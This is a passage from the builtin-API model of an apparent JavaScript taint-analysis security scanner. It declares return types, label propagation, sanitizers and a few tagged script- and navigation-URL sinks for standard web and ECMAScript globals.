    GlobalEscape:             { call: { returnType: 'String', sanitizer: true, sanitizes: ['@escape'] } },
    GlobalBtoa:               { call: { returnType: 'String', sanitizer: true, sanitizes: ['@base64'] } },
    GlobalParseInt:           { call: { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] } },
    GlobalParseFloat:         { call: { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] } },
    GlobalIsNaN:              { call: { returnType: 'Boolean', sanitizer: true, sanitizes: ['@number'] } },
    GlobalIsFinite:           { call: { returnType: 'Boolean', sanitizer: true, sanitizes: ['@number'] } },
    GlobalBigInt: {
      builtinName: 'BigInt',
      call: { returnType: 'BigInt', sanitizer: true, sanitizes: ['@number'] },
      methods: {
        asUintN: { returnType: 'BigInt', sanitizer: true, sanitizes: ['@number'] },
        asIntN:  { returnType: 'BigInt', sanitizer: true, sanitizes: ['@number'] },
      },
    },
    GlobalNumber: {
      builtinName: 'Number',
      call: { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
      construct: { returnType: 'Number' },
      methods: {
        parseInt:      { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        parseFloat:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        isFinite:      { returnType: 'Boolean', sanitizer: true, sanitizes: ['@number'] },
        isInteger:     { returnType: 'Boolean', sanitizer: true, sanitizes: ['@number'] },
        isNaN:         { returnType: 'Boolean', sanitizer: true, sanitizes: ['@number'] },
        isSafeInteger: { returnType: 'Boolean', sanitizer: true, sanitizes: ['@number'] },
      },
    },
    GlobalBoolean:            { builtinName: 'Boolean', call: { returnType: 'Boolean', sanitizer: true, sanitizes: ['@number'] }, construct: { returnType: 'Boolean' } },
    GlobalMath: {
      builtinName: 'Math',
      methods: {
        abs:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        acos:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        acosh:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        asin:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        asinh:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        atan:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        atan2:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        atanh:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        cbrt:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        ceil:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        clz32:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        cos:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        cosh:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        exp:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        expm1:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        floor:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        fround: { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        hypot:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        imul:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        log:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        log1p:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        log2:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        log10:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        max:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        min:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        pow:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        random: { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        round:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        sign:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        sin:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        sinh:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        sqrt:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        tan:    { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        tanh:   { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
        trunc:  { returnType: 'Number', sanitizer: true, sanitizes: ['@number'] },
      },
    },
    GlobalObjectCtor: {
      builtinName: 'Object',
      call: { returnType: 'Object' },
      construct: { returnType: 'Object' },
      methods: {
        getPrototypeOf:           { returnType: 'Object' },
        setPrototypeOf:           { returnType: 'Object', mutatesArgs: [0] },
        keys:                     { returnType: 'Array' },
        values:                   { returnType: 'Array' },
        entries:                  { returnType: 'Array' },
        assign:                   { returnType: 'Object', mutatesArgs: [0] },
        create:                   { returnType: 'Object' },
        defineProperty:           { returnType: 'Object', mutatesArgs: [0] },
        defineProperties:         { returnType: 'Object', mutatesArgs: [0] },
        freeze:                   { returnType: 'Object' },
        seal:                     { returnType: 'Object' },
        isFrozen:                 { returnType: 'Boolean' },
        isSealed:                 { returnType: 'Boolean' },
        is:                       { returnType: 'Boolean' },
        fromEntries:              { returnType: 'Object' },
        hasOwn:                   { returnType: 'Boolean' },
        getOwnPropertyNames:       { returnType: 'Array' },
        getOwnPropertySymbols:     { returnType: 'Array' },
        getOwnPropertyDescriptor:  { returnType: 'Object' },
        getOwnPropertyDescriptors: { returnType: 'Object' },
        isExtensible:              { returnType: 'Boolean' },
        preventExtensions:         { returnType: 'Object' },
        groupBy:                   { returnType: 'Object' },
      },
    },
    GlobalArrayCtor: {
      builtinName: 'Array',
      call: { returnType: 'Array' },
      construct: { returnType: 'Array' },
      methods: {
        isArray:   { returnType: 'Boolean' },
        from:      { returnType: 'Array' },
        fromAsync: { returnType: 'Promise' },
        of:        { returnType: 'Array' },
      },
    },
    GlobalStringCtor: {
      builtinName: 'String',
      call: { returnType: 'String', preservesLabelsFromArg: 0 },
      construct: { returnType: 'String', preservesLabelsFromArg: 0 },
      methods: {
        fromCharCode:  { returnType: 'String' },
        fromCodePoint: { returnType: 'String' },
        raw:           { returnType: 'String' },
      },
    },
    GlobalJSON: {
      builtinName: 'JSON',
      methods: {
        parse:     { preservesLabelsFromArg: 0 },
        stringify: { returnType: 'String', preservesLabelsFromArg: 0 },
      },
    },
    GlobalPromiseCtor: {
      builtinName: 'Promise',
      construct: { returnType: 'Promise' },
      methods: {
        resolve:       { returnType: 'Promise' },
        reject:        { returnType: 'Promise' },
        all:           { returnType: 'Promise' },
        allSettled:    { returnType: 'Promise' },
        race:          { returnType: 'Promise' },
        any:           { returnType: 'Promise' },
        withResolvers: { returnType: 'Object' },
        try:           { returnType: 'Promise' },
      },
    },
    GlobalRegExpCtor: {
      builtinName: 'RegExp',
      call: { returnType: 'RegExp' },
      construct: { returnType: 'RegExp' },
      methods: {
        escape: { returnType: 'String', preservesLabelsFromArg: 0 },
      },
    },
    GlobalDateCtor: {
      builtinName: 'Date',
      call: { returnType: 'String' },
      construct: { returnType: 'Date' },
      methods: {
        now:   { returnType: 'Number' },
        parse: { returnType: 'Number' },
        UTC:   { returnType: 'Number' },
      },
    },
    GlobalErrorCtor:          { builtinName: 'Error',          call: { returnType: 'Error' }, construct: { returnType: 'Error' }, methods: { captureStackTrace: { args: [{}, {}] }, isError: { returnType: 'Boolean' } } },
    GlobalTypeErrorCtor:      { builtinName: 'TypeError',      call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalRangeErrorCtor:     { builtinName: 'RangeError',     call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalSyntaxErrorCtor:    { builtinName: 'SyntaxError',    call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalReferenceErrorCtor: { builtinName: 'ReferenceError', call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalURIErrorCtor:       { builtinName: 'URIError',       call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalEvalErrorCtor:      { builtinName: 'EvalError',      call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalAggregateErrorCtor: { builtinName: 'AggregateError', call: { returnType: 'Error' }, construct: { returnType: 'Error' } },
    GlobalMapCtor: {
      builtinName: 'Map',
      construct: { returnType: 'Map' },
      methods: { groupBy: { returnType: 'Map' } },
    },
    GlobalSetCtor:            { builtinName: 'Set',     construct: { returnType: 'Set' } },
    GlobalWeakMapCtor:        { builtinName: 'WeakMap', construct: { returnType: 'WeakMap' } },
    GlobalWeakSetCtor:        { builtinName: 'WeakSet', construct: { returnType: 'WeakSet' } },
    GlobalWeakRefCtor:        { builtinName: 'WeakRef', construct: { returnType: 'WeakRef' } },
    GlobalProxyCtor: {
      builtinName: 'Proxy',
      noPrototype: true,
      construct: { returnType: 'Object' },
      methods: { revocable: { returnType: 'Object' } },
    },
    GlobalReflect: {
      builtinName: 'Reflect',
      methods: {
        get:            {},
        set:            { returnType: 'Boolean', mutatesArgs: [0] },
        has:            { returnType: 'Boolean' },
        deleteProperty: { returnType: 'Boolean' },
        apply:          {},
        construct:      { returnType: 'Object' },
        ownKeys:        { returnType: 'Array' },
        getPrototypeOf: { returnType: 'Object' },
        setPrototypeOf: { returnType: 'Boolean', mutatesArgs: [0] },
        defineProperty: { returnType: 'Boolean', mutatesArgs: [0] },
        getOwnPropertyDescriptor: { returnType: 'Object' },
        isExtensible:   { returnType: 'Boolean' },
        preventExtensions: { returnType: 'Boolean' },
      },
    },
    GlobalSymbolCtor: {
      builtinName: 'Symbol',
      call: { returnType: 'Symbol' },
      props: {
        iterator:           { readType: 'Symbol' },
        asyncIterator:      { readType: 'Symbol' },
        toStringTag:        { readType: 'Symbol' },
        toPrimitive:        { readType: 'Symbol' },
        hasInstance:        { readType: 'Symbol' },
        species:            { readType: 'Symbol' },
        isConcatSpreadable: { readType: 'Symbol' },
        match:              { readType: 'Symbol' },
        matchAll:           { readType: 'Symbol' },
        replace:            { readType: 'Symbol' },
        search:             { readType: 'Symbol' },
        split:              { readType: 'Symbol' },
        unscopables:        { readType: 'Symbol' },
        dispose:            { readType: 'Symbol' },
        asyncDispose:       { readType: 'Symbol' },
      },
      methods: { for: { returnType: 'Symbol' }, keyFor: { returnType: 'String' } },
    },
    Iterator: {
      extends: 'Object',
      methods: {
        next:    { returnType: 'Object' },
        return:  { returnType: 'Object' },
        throw:   { returnType: 'Object' },
        map:     { returnType: 'Iterator' },
        filter:  { returnType: 'Iterator' },
        take:    { returnType: 'Iterator' },
        drop:    { returnType: 'Iterator' },
        flatMap: { returnType: 'Iterator' },
        reduce:  {},
        toArray: { returnType: 'Array' },
        forEach: {},
        some:    { returnType: 'Boolean' },
        every:   { returnType: 'Boolean' },
        find:    {},
      },
    },
    GlobalIteratorCtor: {
      builtinName: 'Iterator',
      prototypeName: 'Iterator',
      methods: {
        from: { returnType: 'Iterator' },
      },
    },
    GlobalAtomics: {
      builtinName: 'Atomics',
      methods: {
        add:             { returnType: 'Number' },
        and:             { returnType: 'Number' },
        compareExchange: { returnType: 'Number' },
        exchange:        { returnType: 'Number' },
        isLockFree:      { returnType: 'Boolean' },
        load:            { returnType: 'Number' },
        notify:          { returnType: 'Number' },
        or:              { returnType: 'Number' },
        pause:           {},
        store:           { returnType: 'Number' },
        sub:             { returnType: 'Number' },
        wait:            { returnType: 'String' },
        waitAsync:       { returnType: 'Object' },
        xor:             { returnType: 'Number' },
      },
    },
    GlobalFinalizationRegistryCtor: {
      builtinName: 'FinalizationRegistry',
      construct: { returnType: 'FinalizationRegistry' },
    },
    GlobalQueueMicrotask:     { call: { args: [{}], callbackArgs: [0] } },
    GlobalResponseCtor: {
      builtinName: 'Response',
      construct: { returnType: 'Response' },
      methods: {
        json:     { returnType: 'Response' },
        error:    { returnType: 'Response' },
        redirect: { args: [{ sink: 'navigation', severity: 'medium', exploit: 'url-javascript-scheme' }, {}], returnType: 'Response' },
      },
    },
    Worklet: {
      extends: 'Object',
      methods: {
        addModule: {
          args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }],
          returnType: 'Promise',
          effect: { kind: 'resource-load', resourceType: 'script', urlArg: 0 },
        },
      },
    },
    GlobalCSS: {
      builtinName: 'CSS',
      props: {
        paintWorklet:     { readType: 'Worklet' },
        layoutWorklet:    { readType: 'Worklet' },
        animationWorklet: { readType: 'Worklet' },
      },
      methods: {
        escape:   { returnType: 'String', sanitizer: true, sanitizes: ['@cssEscape'] },
        supports: { returnType: 'Boolean' },
      },
    },
    AudioContext: {
      extends: 'EventTarget',
      props: {
        audioWorklet: { readType: 'Worklet' },
      },
    },
    GlobalAudioContextCtor: {
      builtinName: 'AudioContext',
      construct: { returnType: 'AudioContext' },
    },
    ReadableStreamReadResult: {
      extends: 'Object',
      props: {
        value: { readType: 'Uint8Array' },
        done:  { readType: 'Boolean' },
      },
    },
    ReadableStreamDefaultReader: {
      extends: 'Object',
      props: {
        closed: { readType: 'Promise' },
      },
      methods: {
        read:        { returnType: 'Promise', innerType: 'ReadableStreamReadResult', preservesLabelsFromReceiver: true },
        cancel:      { returnType: 'Promise' },
        releaseLock: {},
      },
    },
    ReadableStream: {
      extends: 'Object',
      iteratesType: 'Uint8Array',
      props: { locked: { readType: 'Boolean' } },
      methods: {
        getReader:   { returnType: 'ReadableStreamDefaultReader', preservesLabelsFromReceiver: true },
        cancel:      { returnType: 'Promise' },
        pipeThrough: { returnType: 'ReadableStream', preservesLabelsFromReceiver: true },
        pipeTo:      { returnType: 'Promise' },
        tee:         { returnType: 'Array', preservesLabelsFromReceiver: true },
      },
    },
    WritableStream:           { extends: 'Object', props: { locked: { readType: 'Boolean' } }, methods: { getWriter: { returnType: 'Object' }, abort: { returnType: 'Promise' }, close: { returnType: 'Promise' } } },
    TransformStream:          { extends: 'Object', props: { readable: { readType: 'ReadableStream' }, writable: { readType: 'WritableStream' } } },
    GlobalReadableStreamCtor: { builtinName: 'ReadableStream',  construct: { returnType: 'ReadableStream' } },
    GlobalWritableStreamCtor: { builtinName: 'WritableStream',  construct: { returnType: 'WritableStream' } },
    GlobalTransformStreamCtor:{ builtinName: 'TransformStream', construct: { returnType: 'TransformStream' } },
    GlobalTextEncoderStreamCtor:   { builtinName: 'TextEncoderStream',   construct: { returnType: 'TransformStream' } },
    GlobalTextDecoderStreamCtor:   { builtinName: 'TextDecoderStream',   construct: { returnType: 'TransformStream' } },
    GlobalCompressionStreamCtor:   { builtinName: 'CompressionStream',   construct: { returnType: 'TransformStream' } },
    GlobalDecompressionStreamCtor: { builtinName: 'DecompressionStream', construct: { returnType: 'TransformStream' } },
    AbortSignal:              { extends: 'EventTarget', props: { aborted: { readType: 'Boolean' }, reason: {} }, methods: { throwIfAborted: {} } },
    AbortController:          { extends: 'Object', props: { signal: { readType: 'AbortSignal' } }, methods: { abort: {} } },
    GlobalAbortControllerCtor:{ builtinName: 'AbortController', construct: { returnType: 'AbortController' } },
    GlobalAbortSignalCtor:    { builtinName: 'AbortSignal',     methods: { abort: { returnType: 'AbortSignal' }, timeout: { returnType: 'AbortSignal' }, any: { returnType: 'AbortSignal' } } },
    CookieListItem: {
      extends: 'Object',
      props: {
        name:     { source: 'cookie', delivery: 'cookie', readType: 'String' },
        value:    { source: 'cookie', delivery: 'cookie', readType: 'String' },
        domain:   { readType: 'String', nullable: true },
        path:     { readType: 'String' },
        expires:  { readType: 'Number', nullable: true },
        secure:   { readType: 'Boolean' },
        sameSite: { readType: 'String' },
      },
    },
    CookieStore: {
      extends: 'EventTarget',
      methods: {
        get:    { source: 'cookie', delivery: 'cookie', returnType: 'Promise', innerType: 'CookieListItem' },
        getAll: { source: 'cookie', delivery: 'cookie', returnType: 'Promise', innerType: 'Array' },
        set:    { returnType: 'Promise', invalidatesSource: ['cookie'] },
        delete: { returnType: 'Promise', invalidatesSource: ['cookie'] },
      },
    },
    URLPatternComponentResult: {
      extends: 'Object',
      props: {
        input:  { readType: 'String' },
        groups: { readType: 'Object' },
      },
    },
    URLPatternResult: {
      extends: 'Object',
      props: {
        inputs:   { readType: 'Array' },
        protocol: { readType: 'URLPatternComponentResult' },
        username: { readType: 'URLPatternComponentResult' },
        password: { readType: 'URLPatternComponentResult' },
        hostname: { readType: 'URLPatternComponentResult' },
        port:     { readType: 'URLPatternComponentResult' },
        pathname: { readType: 'URLPatternComponentResult' },
        search:   { readType: 'URLPatternComponentResult' },
        hash:     { readType: 'URLPatternComponentResult' },
      },
    },
    URLPattern: {
      extends: 'Object',
      props: {
        protocol:        { readType: 'String' },
        username:        { readType: 'String' },
        password:        { readType: 'String' },
        hostname:        { readType: 'String' },
        port:            { readType: 'String' },
        pathname:        { readType: 'String' },
        search:          { readType: 'String' },
        hash:            { readType: 'String' },
        hasRegExpGroups: { readType: 'Boolean' },
      },
      methods: {
        test: { returnType: 'Boolean' },
        exec: { returnType: 'URLPatternResult', nullable: true, preservesLabelsFromArg: 0 },
      },
    },
    GlobalURLPatternCtor: {
      builtinName: 'URLPattern',
      construct: { returnType: 'URLPattern' },
    },
    IntlListFormat: {
      extends: 'Object',
      methods: {
        format:          { returnType: 'String', preservesLabelsFromArg: 0 },
        formatToParts:   { returnType: 'Array', preservesLabelsFromArg: 0 },
        resolvedOptions: { returnType: 'Object' },
      },
    },
    GlobalIntlListFormatCtor: {
      builtinName: 'ListFormat',
      construct: { returnType: 'IntlListFormat' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    IntlDateTimeFormat: {
      extends: 'Object',
      methods: {
        format:             { returnType: 'String', preservesLabelsFromArg: 0 },
        formatToParts:      { returnType: 'Array', preservesLabelsFromArg: 0 },
        formatRange:        { returnType: 'String', preservesLabelsFromArgs: true },
        formatRangeToParts: { returnType: 'Array', preservesLabelsFromArgs: true },
        resolvedOptions:    { returnType: 'Object' },
      },
    },
    GlobalIntlDateTimeFormatCtor: {
      builtinName: 'DateTimeFormat',
      call: { returnType: 'IntlDateTimeFormat' },
      construct: { returnType: 'IntlDateTimeFormat' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    IntlNumberFormat: {
      extends: 'Object',
      methods: {
        format:             { returnType: 'String', preservesLabelsFromArg: 0 },
        formatToParts:      { returnType: 'Array', preservesLabelsFromArg: 0 },
        formatRange:        { returnType: 'String', preservesLabelsFromArgs: true },
        formatRangeToParts: { returnType: 'Array', preservesLabelsFromArgs: true },
        resolvedOptions:    { returnType: 'Object' },
      },
    },
    GlobalIntlNumberFormatCtor: {
      builtinName: 'NumberFormat',
      call: { returnType: 'IntlNumberFormat' },
      construct: { returnType: 'IntlNumberFormat' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    IntlCollator: {
      extends: 'Object',
      methods: {
        compare:         { returnType: 'Number' },
        resolvedOptions: { returnType: 'Object' },
      },
    },
    GlobalIntlCollatorCtor: {
      builtinName: 'Collator',
      call: { returnType: 'IntlCollator' },
      construct: { returnType: 'IntlCollator' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    IntlPluralRules: {
      extends: 'Object',
      methods: {
        select:          { returnType: 'String' },
        selectRange:     { returnType: 'String' },
        resolvedOptions: { returnType: 'Object' },
      },
    },
    GlobalIntlPluralRulesCtor: {
      builtinName: 'PluralRules',
      construct: { returnType: 'IntlPluralRules' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    IntlRelativeTimeFormat: {
      extends: 'Object',
      methods: {
        format:          { returnType: 'String', preservesLabelsFromArgs: true },
        formatToParts:   { returnType: 'Array', preservesLabelsFromArgs: true },
        resolvedOptions: { returnType: 'Object' },
      },
    },
    GlobalIntlRelativeTimeFormatCtor: {
      builtinName: 'RelativeTimeFormat',
      construct: { returnType: 'IntlRelativeTimeFormat' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    IntlDisplayNames: {
      extends: 'Object',
      methods: {
        of:              { returnType: 'String', nullable: true, preservesLabelsFromArg: 0 },
        resolvedOptions: { returnType: 'Object' },
      },
    },
    GlobalIntlDisplayNamesCtor: {
      builtinName: 'DisplayNames',
      construct: { returnType: 'IntlDisplayNames' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    IntlSegmentData: {
      extends: 'Object',
      props: {
        segment:    { readType: 'String' },
        index:      { readType: 'Number' },
        input:      { readType: 'String' },
        isWordLike: { readType: 'Boolean' },
      },
    },
    IntlSegments: {
      extends: 'Object',
      innerType: 'IntlSegmentData',
      methods: {
        containing: { returnType: 'IntlSegmentData', nullable: true },
      },
    },
    IntlSegmenter: {
      extends: 'Object',
      methods: {
        segment:         { returnType: 'IntlSegments', preservesLabelsFromArg: 0 },
        resolvedOptions: { returnType: 'Object' },
      },
    },
    GlobalIntlSegmenterCtor: {
      builtinName: 'Segmenter',
      construct: { returnType: 'IntlSegmenter' },
      methods: { supportedLocalesOf: { returnType: 'Array' } },
    },
    GlobalIntl: {
      builtinName: 'Intl',
      props: {
        ListFormat:         { readType: 'GlobalIntlListFormatCtor' },
        DateTimeFormat:     { readType: 'GlobalIntlDateTimeFormatCtor' },
        NumberFormat:       { readType: 'GlobalIntlNumberFormatCtor' },
        Collator:           { readType: 'GlobalIntlCollatorCtor' },
        PluralRules:        { readType: 'GlobalIntlPluralRulesCtor' },
        RelativeTimeFormat: { readType: 'GlobalIntlRelativeTimeFormatCtor' },
        DisplayNames:       { readType: 'GlobalIntlDisplayNamesCtor' },
        Segmenter:          { readType: 'GlobalIntlSegmenterCtor' },
      },
      methods: {
        getCanonicalLocales: { returnType: 'Array' },
        supportedValuesOf:   { returnType: 'Array' },
      },
    },
    GlobalEventCtor:          { builtinName: 'Event',       construct: { returnType: 'Event' } },
    GlobalCustomEventCtor:    { builtinName: 'CustomEvent', construct: { returnType: 'CustomEvent' } },
    GlobalArrayBufferCtor:    { builtinName: 'ArrayBuffer', construct: { returnType: 'ArrayBuffer' }, methods: { isView: { returnType: 'Boolean' } } },
    GlobalSharedArrayBufferCtor: { builtinName: 'SharedArrayBuffer', construct: { returnType: 'ArrayBuffer' } },
    GlobalDataViewCtor:       { builtinName: 'DataView',    construct: { returnType: 'DataView' } },
    GlobalTypedArrayCtor:     { builtinName: 'TypedArray',  prototypeName: 'TypedArray', methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalUint8ArrayCtor:     { builtinName: 'Uint8Array',  construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalInt8ArrayCtor:      { builtinName: 'Int8Array',   construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalUint8ClampedArrayCtor: { builtinName: 'Uint8ClampedArray', construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalInt16ArrayCtor:     { builtinName: 'Int16Array',  construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalUint16ArrayCtor:    { builtinName: 'Uint16Array', construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalInt32ArrayCtor:     { builtinName: 'Int32Array',  construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalUint32ArrayCtor:    { builtinName: 'Uint32Array', construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalFloat16ArrayCtor:   { builtinName: 'Float16Array', construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalFloat32ArrayCtor:   { builtinName: 'Float32Array',construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalFloat64ArrayCtor:   { builtinName: 'Float64Array',construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalBigInt64ArrayCtor:  { builtinName: 'BigInt64Array',construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalBigUint64ArrayCtor: { builtinName: 'BigUint64Array',construct: { returnType: 'Uint8Array' }, methods: { from: { returnType: 'Uint8Array' }, of: { returnType: 'Uint8Array' } } },
    GlobalImageCtor: {
      construct: { returnType: 'HTMLImageElement' },
    },
    GlobalAudioCtor: {
      construct: {
        returnType: 'HTMLAudioElement',
        effect: { kind: 'resource-load', resourceType: 'media', urlArg: 0 },
      },
    },
    GlobalEventTargetCtor:       { builtinName: 'EventTarget',       prototypeName: 'EventTarget',       construct: { returnType: 'EventTarget' } },
    GlobalWindowCtor:            { builtinName: 'Window',            prototypeName: 'Window' },
    GlobalDocumentFragmentCtor:  { builtinName: 'DocumentFragment',  prototypeName: 'DocumentFragment',  construct: { returnType: 'DocumentFragment' } },
    GlobalNodeCtor:              { builtinName: 'Node',              prototypeName: 'Node' },
    GlobalElementCtor:           { builtinName: 'Element',           prototypeName: 'Element' },
    GlobalHTMLElementCtor:       { builtinName: 'HTMLElement',       prototypeName: 'HTMLElement' },
    GlobalHTMLIFrameElementCtor: { builtinName: 'HTMLIFrameElement', prototypeName: 'HTMLIFrameElement' },
    GlobalHTMLCanvasElementCtor: { builtinName: 'HTMLCanvasElement', prototypeName: 'HTMLCanvasElement' },
    GlobalHTMLScriptElementCtor: { builtinName: 'HTMLScriptElement', prototypeName: 'HTMLScriptElement' },
    GlobalHTMLAnchorElementCtor: { builtinName: 'HTMLAnchorElement', prototypeName: 'HTMLAnchorElement' },
    GlobalHTMLImageElementCtor:  { builtinName: 'HTMLImageElement',  prototypeName: 'HTMLImageElement' },
    FontFace: {
      extends: 'Object',
      props: {
        family:  { readType: 'String' },
        status:  { readType: 'String' },
        loaded:  { readType: 'Promise', innerType: 'FontFace' },
      },
      methods: {
        load: { returnType: 'Promise', innerType: 'FontFace' },
      },
    },
    GlobalFontFaceCtor: {
      construct: {
        returnType: 'FontFace',
        effect: { kind: 'resource-load', resourceType: 'font', cssUrlArg: 1 },
      },
    },
    Request: {
      extends: 'Object',
      props: {
        url:         { readType: 'String' },
        method:      { readType: 'String' },
        headers:     { readType: 'Headers' },
        body:        { readType: 'ReadableStream' },
        bodyUsed:    { readType: 'Boolean' },
        signal:      { readType: 'AbortSignal' },
        mode:        { readType: 'String' },
        credentials: { readType: 'String' },
        cache:       { readType: 'String' },
        redirect:    { readType: 'String' },
        referrer:    { readType: 'String' },
        integrity:   { readType: 'String' },
      },
      methods: {
        clone:       { returnType: 'Request' },
        text:        { returnType: 'Promise', innerType: 'String' },
        json:        { returnType: 'Promise', innerType: 'Object' },
        blob:        { returnType: 'Promise', innerType: 'Blob' },
        arrayBuffer: { returnType: 'Promise', innerType: 'ArrayBuffer' },
        formData:    { returnType: 'Promise', innerType: 'FormData' },
        bytes:       { returnType: 'Promise', innerType: 'Uint8Array' },
      },
    },
    GlobalRequestCtor: {
      construct: {
        returnType: 'Request',
      },
    },
    SharedWorker: {
      extends: 'EventTarget',
    },
    GlobalSharedWorkerCtor: {
      construct: {
        returnType: 'SharedWorker',
        args: [{ sink: 'url', severity: 'high', exploit: 'url-script' }, {}],
        effect: { kind: 'resource-load', resourceType: 'worker', urlArg: 0 },
      },
    },
    MessageChannel: {
      props: {
        port1: { readType: 'MessagePort' },
        port2: { readType: 'MessagePort' },
      },
    },
    GlobalMessageChannelCtor: {
      construct: { returnType: 'MessageChannel' },
    },
    TextEncoder: {
      props: {
        encoding: { readType: 'String' },
      },
      methods: {
        encode:     { returnType: 'Uint8Array', preservesLabelsFromArg: 0, smtOp: 'identityArg0' },
        encodeInto: { returnType: 'Object' },
      },
    },
    TextDecoder: {
      props: {
        encoding:  { readType: 'String' },
        fatal:     { readType: 'Boolean' },
        ignoreBOM: { readType: 'Boolean' },
      },
      methods: {
        decode: { returnType: 'String', preservesLabelsFromArg: 0, smtOp: 'identityArg0' },
      },
    },
    GlobalTextEncoderCtor: { construct: { returnType: 'TextEncoder' } },
    GlobalTextDecoderCtor: { construct: { returnType: 'TextDecoder' } },
    Console: {
      methods: {
        log: {}, warn: {}, error: {}, info: {}, debug: {}, trace: {},
        dir: {}, table: {}, group: {}, groupCollapsed: {}, groupEnd: {},
        time: {}, timeEnd: {}, assert: {}, clear: {}, count: {},
      },
    },
    AsyncFunction: { extends: 'Function' },
    GeneratorFunction: { extends: 'Function' },
    AsyncGeneratorFunction: { extends: 'Function' },
    AsyncIterator: { extends: 'Object' },
    Generator: {
      extends: 'Iterator',
      methods: {
        next:   { returnType: 'Object' },
        return: { returnType: 'Object' },
        throw:  { returnType: 'Object' },
      },
    },
    AsyncGenerator: {
      extends: 'AsyncIterator',
      methods: {
        next:   { returnType: 'Promise' },
        return: { returnType: 'Promise' },
        throw:  { returnType: 'Promise' },
      },
    },
    TypeError:      { extends: 'Error' },
    RangeError:     { extends: 'Error' },
    SyntaxError:    { extends: 'Error' },
    ReferenceError: { extends: 'Error' },
    URIError:       { extends: 'Error' },
    EvalError:      { extends: 'Error' },
    AggregateError: { extends: 'Error', props: { errors: { readType: 'Array' } } },
    SharedArrayBuffer: {
      extends: 'Object',
      props: { byteLength: { readType: 'Number' } },
      methods: { slice: { returnType: 'SharedArrayBuffer' } },
    },
    FinalizationRegistry: {
      extends: 'Object',
      methods: { register: {}, unregister: { returnType: 'Boolean' } },
    },
    TypedArray: {
      extends: 'Object',
      props: {
        buffer:     { readType: 'ArrayBuffer' },
        byteLength: { readType: 'Number' },
        byteOffset: { readType: 'Number' },
